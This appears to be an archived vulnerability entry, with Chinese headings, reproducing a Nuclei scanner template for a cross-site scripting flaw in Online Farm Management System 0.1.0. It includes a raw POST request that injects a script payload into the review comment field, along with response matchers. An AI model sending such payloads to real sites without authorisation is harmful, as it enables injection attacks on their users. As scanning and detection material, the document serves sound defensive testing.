---
title: 'onlinefarm-management-xss: Online Farm Management System 0.1.0 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Online Farm Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/onlinefarm-management-xss.yaml
biupoc_url: https://poc.biu.life/ti/cf8tlPMGJHRh0poYLAWxmzqClai6-lOyKYEYNs4wP5J9JAyQisuvulsRhS5Aedf-qeskLvKuLkEjaZO6aO3rs68hw_Iis5NOhIdEzID57S-JCKqx52Q32FIZWH_f-eagcw
references:
- https://www.exploit-db.com/exploits/48673
- https://www.sourcecodester.com/php/14198/online-farm-management-system-phpmysql.html
- https://www.campcodes.com/projects/php/249/farm-management-system-in-php-mysql/
---

# onlinefarm-management-xss: Online Farm Management System 0.1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cf8tlPMGJHRh0poYLAWxmzqClai6-lOyKYEYNs4wP5J9JAyQisuvulsRhS5Aedf-qeskLvKuLkEjaZO6aO3rs68hw_Iis5NOhIdEzID57S-JCKqx52Q32FIZWH_f-eagcw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Online Farm Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Online Farm Management System 0.1.0 contains a cross-site scripting vulnerability via the review.php file.

## PoC

```yaml
id: onlinefarm-management-xss

info:
  name: Online Farm Management System 0.1.0 - Cross-Site Scripting
  author: arafatansari
  severity: high
  description: |
    Online Farm Management System 0.1.0 contains a cross-site scripting vulnerability via the review.php file.
  reference:
    - https://www.exploit-db.com/exploits/48673
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
  tags: onlinefarm,cms,xss,edb,vuln

http:
  - raw:
      - |
        POST /reviewInput.php?pid=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        comment=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E&rating=0

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<em style="color: black;"><script>alert(document.domain)</script>'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402204b0b1da01374c804bdb169e427db816c78bea2ceddd155bf698b46b4dd7519d802207b2258e297ab6f1c7ee2cfc02894796f52d2f3839c17f5ff3b1467257f585537:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_onlinefarm-management-xss-online-farm-management-system-0-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_onlinefarm-management-xss-online-farm-management-system-0-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/onlinefarm-management-xss.yaml
- https://www.exploit-db.com/exploits/48673
- https://www.sourcecodester.com/php/14198/online-farm-management-system-phpmysql.html
- https://www.campcodes.com/projects/php/249/farm-management-system-in-php-mysql/
